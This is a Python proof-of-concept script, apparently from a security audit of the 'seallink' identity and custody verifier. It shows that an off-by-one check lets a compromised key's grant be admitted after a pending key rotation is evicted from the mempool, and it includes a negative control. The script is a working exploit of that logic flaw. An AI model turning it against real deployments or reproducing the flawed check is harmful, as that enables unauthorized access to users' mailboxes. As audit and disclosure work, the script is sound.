#!/usr/bin/env python3
"""PoC H-10 [Class I — HIGH]: Evicted mempool NAME_ROLE_CHANGED closure bypass at recent_block == tip_height + 1.

Citations:
  - Spec: spec/SPEC-03-identity-and-custody.md §1.2 (SL-IDEN-004, L44);
          spec/SPEC-02-ledger-and-names.md §3.3(6) (L157); spec/SPEC-00-architecture.md §2 (SL-ARCH-003, L51)
  - Impl: tools/seallink_verifier.py:4750 (_first_role_change_height returns chain.tip_height + 1),
          tools/seallink_verifier.py:20904-20919 (journals NAME_ROLE_CHANGED with retired_before_height = tip + 1),
          tools/seallink_verifier.py:20734-20738 (Step 6c only blocks root_recent_h < ex_rbh)

Demonstrates:
  - Step 1: At tip=100, cold owner broadcasts SIGHASH_ALL mempool rotation M1 (K1 -> K2).
    Verifier observes M1, refuses G1 (recent_block=99) with NAME_ROLE_CHANGED, and journals
    durable NAME_ROLE_CHANGED(K1, retired_before_height=101).
  - Step 2 (Positive exploit): M1 is evicted before confirming; chain advances to tip=102 with K1
    still confirmed on-chain. Compromised K1 signs fresh G_evil with recent_block=101.
    Because 101 < 101 is False, Step 6c skips the durable closure and verify_invocation ADMITS G_evil!
  - Negative control: G_old signed by K1 with recent_block=100 (< 101) IS refused NAME_ROLE_CHANGED.
"""
from __future__ import annotations

import sys

import seallink_ref as sl
import seallink_verifier as sv


def _mk_chain(tip_h: int, now: int) -> dict:
    tip_hash = sl.sha256(f"blk-{tip_h}".encode()).hex()
    blocks = {sl.sha256(f"blk-{h}".encode()).hex(): h for h in range(0, tip_h + 1)}
    return {
        "network": "regtest",
        "genesis": "00" * 32,
        "tip_height": tip_h,
        "tip_hash": tip_hash,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "comparison_peers": [{"id": "p1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
        "now": now,
        "clock_watermark": now - 10,
        "clock_source": "operational_memory",
        "tip_header_time": now - 60,
        "tip_first_sight": now - 50,
        "tip_median_time_past": now - 120,
        "credible_utc_interval": [now - 60, now + 60],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": tip_hash, "now": now},
            "end": {"height": tip_h, "hash": tip_hash, "now": now},
        },
        "rebracket_tip": {
            "height": tip_h,
            "hash": tip_hash,
            "now": now,
            "header_time": now - 60,
            "first_sight": now - 50,
        },
        "blocks": blocks,
        "block_times": {str(h): now - 120 - (tip_h - h) * 60 for h in range(0, tip_h + 1)},
        "names": {},
        "name_registrations": {},
        "txs": {},
        "manifests": {},
    }


def main() -> int:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema required"

    sk_own = sl.deterministic_privkey("h10-own")
    pol_own = {"kind": "key", "pk": sl.compressed_pubkey(sk_own)}
    spk_own, _ = sl.compile_script_policy(pol_own)

    sk_k1 = sl.deterministic_privkey("h10-k1")
    pk_k1 = sl.xonly_pubkey(sk_k1)
    sk_k2 = sl.deterministic_privkey("h10-k2")
    pk_k2 = sl.xonly_pubkey(sk_k2)
    sk_agt = sl.deterministic_privkey("h10-agt")
    pk_agt = sl.xonly_pubkey(sk_agt)
    sk_svc = sl.deterministic_privkey("h10-svc")
    pk_svc = sl.xonly_pubkey(sk_svc)
    sk_svc_o = sl.deterministic_privkey("h10-svc-o")
    pol_svc = {"kind": "key", "pk": sl.compressed_pubkey(sk_svc_o)}
    sk_att_seal = sl.deterministic_privkey("h10-att-seal")
    pol_att_seal = {"kind": "key", "pk": sl.compressed_pubkey(sk_att_seal)}
    spk_att_seal, _ = sl.compile_script_policy(pol_att_seal)

    reg_iss = {"txid": "a0" * 32, "vout": 0}
    reg_svc = {"txid": "b0" * 32, "vout": 0}
    exec_pin = {"name": "id/svc", "owner_policy": pol_svc, "registration": reg_svc}

    man_alice = {
        "network": "regtest",
        "owner": "id/alice",
        "providers": [{"label": "work", "provider": exec_pin, "service_type": "mail"}],
        "seq": 1,
        "type": "seallink-manifest/1",
    }
    man_alice_h = sl.content_addr(man_alice)

    u_iss0 = {
        "confirmed_height": 90,
        "block_hash": sl.sha256(b"blk-90").hex(),
        "op": "NAME_FIRSTUPDATE",
        "txid": "a0" * 32,
        "vout": 0,
        "owner_policy": pol_own,
        "firstupdate_self_funded": True,
        "output_script_hex": sl.encode_name_output(
            "NAME_FIRSTUPDATE",
            spk_own,
            name=b"id/alice",
            rand=b"\x01" * 8,
            value=sl.jcs_encode({"link": {"grant": pk_k1}, "m": {"h": man_alice_h, "s": 1}}),
        ).hex(),
    }
    m1 = {
        "op": "NAME_UPDATE",
        "txid": "a1" * 32,
        "vout": 0,
        "owner_policy": pol_own,
        "prev_input": {"txid": "a0" * 32, "vout": 0, "witness_policy": pol_own, "sighash_bytes": [0x01]},
        "output_script_hex": sl.encode_name_output(
            "NAME_UPDATE",
            spk_own,
            name=b"id/alice",
            value=sl.jcs_encode({"link": {"grant": pk_k2}, "m": {"h": man_alice_h, "s": 1}}),
        ).hex(),
    }

    def make_gi(ch: dict, recent_h: int, iss_h: int, nonce_hex: str, now_ts: int, tag: str):
        fund_tx = sl.sha256(f"fund-{tag}".encode()).hex()
        seal_tx = sl.sha256(f"seal-{tag}".encode()).hex()
        iss_tx = sl.sha256(f"iss-{tag}".encode()).hex()
        gp = {
            "capabilities": [
                {
                    "action": "mail/list",
                    "quotas": [
                        {"kind": "seallink/count", "max": "10", "resource": "mailbox:id/alice:work", "unit": "calls", "window": "term"}
                    ],
                    "target": "mailbox:id/alice:work",
                    "where": {"folder": {"eq": "inbox"}},
                }
            ],
            "executor": {"key": pk_svc, "name": "id/svc"},
            "genesis": "00" * 32,
            "issuer": {"name": "id/alice", "owner_policy": pol_own, "registration": reg_iss, "role_policy": {"m": 1, "pks": [pk_k1]}},
            "network": "regtest",
            "not_after_height": recent_h + 10,
            "not_before_height": recent_h,
            "recent_block": sl.sha256(f"blk-{recent_h}".encode()).hex(),
            "recipient": {"key": pk_agt, "mode": "key"},
            "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": {"script_policy": pol_att_seal, "txid": seal_tx, "vout": 0}},
            "type": "seallink-grant/1",
        }
        g = sl.sign_envelope(gp, [sk_k1])
        gid = sl.object_id(gp)
        iss_dig = sl.signing_digest({"genesis": "00" * 32, "grant_content_addr": sl.content_addr(g), "grant_id": gid, "type": "seallink-issuance/1"}).hex()
        ch["txs"][fund_tx] = {
            "confirmed_height": recent_h - 1,
            "block_hash": sl.sha256(f"blk-{recent_h - 1}".encode()).hex(),
            "outputs": {"0": {"script_pubkey_hex": spk_att_seal.hex(), "value_sat": 10000}},
        }
        ch["txs"][seal_tx] = {
            "confirmed_height": recent_h,
            "block_hash": sl.sha256(f"blk-{recent_h}".encode()).hex(),
            "inputs": [sv.make_segwit_input(fund_tx, 0, witness_extra=[pol_att_seal["pk"]], prevout_script_pubkey_hex=spk_att_seal.hex())],
            "outputs": {
                "0": {"script_pubkey_hex": spk_att_seal.hex(), "value_sat": 546},
                "1": {"script_pubkey_hex": spk_att_seal.hex(), "value_sat": 546},
            },
        }
        ch["txs"][iss_tx] = {
            "confirmed_height": iss_h,
            "block_hash": sl.sha256(f"blk-{iss_h}".encode()).hex(),
            "inputs": [sv.make_segwit_input(seal_tx, 1, witness_extra=[pol_att_seal["pk"]], prevout_script_pubkey_hex=spk_att_seal.hex())],
            "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, iss_dig).hex(), "value_sat": 0}},
        }
        inv = sl.sign_envelope(
            {
                "action": "mail/list",
                "arguments": {"folder": "inbox", "page": 0},
                "executor": {"key": pk_svc, "name": "id/svc"},
                "exp": now_ts + 300,
                "genesis": "00" * 32,
                "iat": now_ts,
                "network": "regtest",
                "nonce": nonce_hex,
                "proof_path": [{"grant_id": gid, "issuance_txid": iss_tx}],
                "target": "mailbox:id/alice:work",
                "type": "seallink-invocation/1",
            },
            [sk_agt],
        )
        return g, inv

    v = sv.Tier1Verifier("regtest", "00" * 32)
    journal = sv.FencedJournal("aa" * 32, chain_scope=("regtest", "00" * 32))
    ecfg = {
        "actions": ["mail/list"],
        "key": pk_svc,
        "name": "id/svc",
        "pin": exec_pin,
        "mailbox_bindings": {"mailbox:id/alice:work": {"name": "id/alice", "owner_policy": pol_own, "registration": reg_iss}},
    }

    # Step 1: Observe mempool rotation M1 (K1 -> K2) at tip=100; journal persists retired_before_height=101
    ch1 = _mk_chain(tip_h=100, now=1770000000)
    ch1["names"]["id/alice"] = {"registration": reg_iss, "updates": [u_iss0], "mempool_updates": [m1]}
    ch1["name_registrations"]["id/alice"] = [ch1["names"]["id/alice"]]
    g1, i1 = make_gi(ch1, 99, 100, "11" * 32, 1770000000, "g1")
    r1 = v.verify_invocation(i1, {"grants": [g1], "manifests": {man_alice_h: man_alice}}, sv.ChainView(ch1), journal, ecfg)
    assert r1.verdict == "REFUSE" and r1.refusal_code == "NAME_ROLE_CHANGED", r1
    assert len(journal.closures) == 1
    cl_entry = next(iter(journal.closures.values()))
    assert cl_entry["cause"] == "NAME_ROLE_CHANGED" and cl_entry["subject"]["retired_before_height"] == 101

    # Step 2 (Positive exploit): M1 evicted from mempool at tip=102; compromised K1 signs G_evil at recent_block=101 -> ADMIT!
    ch2 = _mk_chain(tip_h=102, now=1770000120)
    ch2["names"]["id/alice"] = {"registration": reg_iss, "updates": [u_iss0]}
    ch2["name_registrations"]["id/alice"] = [ch2["names"]["id/alice"]]
    g_evil, i_evil = make_gi(ch2, 101, 102, "22" * 32, 1770000120, "gevil")
    r_exploit = v.verify_invocation(i_evil, {"grants": [g_evil], "manifests": {man_alice_h: man_alice}}, sv.ChainView(ch2), journal, ecfg)
    assert r_exploit.verdict == "ADMIT", f"expected ADMIT exploit, got {r_exploit}"
    print("PASS [positive/Class I]: evicted mempool NAME_ROLE_CHANGED(retired_before_height=101) bypassed by fresh compromised-K1 grant at recent_block=101 -> ADMIT")

    # Negative control: Grant from compromised K1 with recent_block=100 (< 101) IS blocked by the journal closure!
    g_old, i_old = make_gi(ch2, 100, 101, "33" * 32, 1770000120, "gold")
    r_ctrl = v.verify_invocation(i_old, {"grants": [g_old], "manifests": {man_alice_h: man_alice}}, sv.ChainView(ch2), journal, ecfg)
    assert r_ctrl.verdict == "REFUSE" and r_ctrl.refusal_code == "NAME_ROLE_CHANGED", r_ctrl
    print("PASS [negative control]: compromised-K1 grant at recent_block=100 (< 101) refused NAME_ROLE_CHANGED")
    return 0


if __name__ == "__main__":
    sys.exit(main())
